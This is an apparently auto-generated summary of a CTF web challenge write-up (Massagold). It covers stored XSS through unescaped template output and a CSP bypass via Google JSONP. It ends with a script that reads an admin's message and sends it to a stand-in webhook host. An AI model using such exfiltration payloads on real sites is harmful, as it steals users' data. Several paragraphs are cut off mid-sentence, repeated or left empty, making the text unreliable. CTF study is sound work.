# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3BA6591C6B1DDDE2`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: web/Massagold/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/web/Massagold/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Massagold 22nd June 2026 Prepared By: lordrukie Challenge Author(s): lordrukie Difficulty: Very Easy

## Concept

Now we check how a message body is placed into the page. The message template renders message.content with unescaped EJS output. That gives us stored HTML injection in a message body. Since the admin bot opens messages sent to admin, this turns into stored XSS. The CSP allows JavaScript from the application itself and from www.googleapis.com. A simple Google search around CSP bypass and JSONP leads us to https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html. HackTricks explains that JSONP endpoints on a trusted script-src domain can be useful when the endpoint reflects a callback value into a JavaScript response. Since www.googleapis.com is trusted here, we

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Web application source code review
- Web vulnerability identification and exploitation
- Web security policy analysis

## Tools

file

## Phases

### exploitation: Analyzing the source code

The seed script creates several users during startup. It reads /flag.txt and puts the flag inside a message sent to admin. Messages are stored with a sender, a recipient, and raw content. The message route only returns messages owned by the current session user. That means the flag message can be read by the admin session. When a message is sent to admin, the application enqueues a bot visit as admin to the newly created message. The bot logs in with the admin credentials and opens the message U

```js
const flagPath = '/flag.txt';

const flag = fs.existsSync(flagPath)
  ? fs.readFileSync(flagPath, 'utf8').trim()
  : 'flag file missing';

await createMessage(
  users.archivist,
  users.admin,
  `Archive notice:\n\nThe sealed royal record reads:\n${flag}`
);
```

**Expected:** returns messages owned by the current session user.

### exploitation: Analyzing the source code (command 2)

The seed script creates several users during startup. It reads /flag.txt and puts the flag inside a message sent to admin. Messages are stored with a sender, a recipient, and raw content. The message route only returns messages owned by the current session user. That means the flag message can be read by the admin session. When a message is sent to admin, the application enqueues a bot visit as admin to the newly created message. The bot logs in with the admin credentials and opens the message U

```js
await run(`
  INSERT INTO messages (
    sender_id,
    recipient_id,
    from_label,
    content
  )
  VALUES (?, ?, ?, ?)
`, [
  sender.id,
  recipient.id,
  sender.username,
  content
]);
```

**Expected:** returns messages owned by the current session user.

### exploitation: Analyzing the source code (command 3)

The seed script creates several users during startup. It reads /flag.txt and puts the flag inside a message sent to admin. Messages are stored with a sender, a recipient, and raw content. The message route only returns messages owned by the current session user. That means the flag message can be read by the admin session. When a message is sent to admin, the application enqueues a bot visit as admin to the newly created message. The bot logs in with the admin credentials and opens the message U

```js
const message = await get(`
  SELECT
    messages.id,
    messages.from_label,
    messages.content,
    messages.created_at,
    users.username AS sender_username
  FROM messages
  JOIN users ON users.id = messages.sender_id
  WHERE messages.id = ?
    AND messages.recipient_id = ?
`, [req.params.id, req.session.user.id]);
```

**Expected:** returns messages owned by the current session user.

### analysis: Finding the vulnerability

Now we check how a message body is placed into the page. The message template renders message.content with unescaped EJS output. That gives us stored HTML injection in a message body. Since the admin bot opens messages sent to admin, this turns into stored XSS. The CSP allows JavaScript from the application itself and from www.googleapis.com. A simple Google search around CSP bypass and JSONP leads us to https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html. Hac

Documented artifact:

**Expected:** output.

### analysis: Finding the vulnerability (command 2)

Now we check how a message body is placed into the page. The message template renders message.content with unescaped EJS output. That gives us stored HTML injection in a message body. Since the admin bot opens messages sent to admin, this turns into stored XSS. The CSP allows JavaScript from the application itself and from www.googleapis.com. A simple Google search around CSP bypass and JSONP leads us to https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html. Hac

Documented artifact:

**Expected:** output.

### exploitation: Exploitation

Now we have XSS. The next question is how we obtain the flag. As we saw before, the flag is stored inside one of the messages for admin. We cannot steal the admin cookie because the HttpOnly option is enabled. We can still read the message response in the admin session and send it back to our webhook. The JavaScript logic looks like this. We register an account, send the payload to admin, and wait for the bot to open the message. Once the script runs in the admin session, it reads /messages/1 an

```js
fetch(`/messages/1`)
    .then(function f1(r) {
        console.log(r);
        return r.text();
    })
    .then(function f2(txt) {
        console.log(txt);
        location.href = `https://ourwebhooksite.com?` + btoa(txt);
    });
```

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `web/Massagold/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/web/Massagold/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
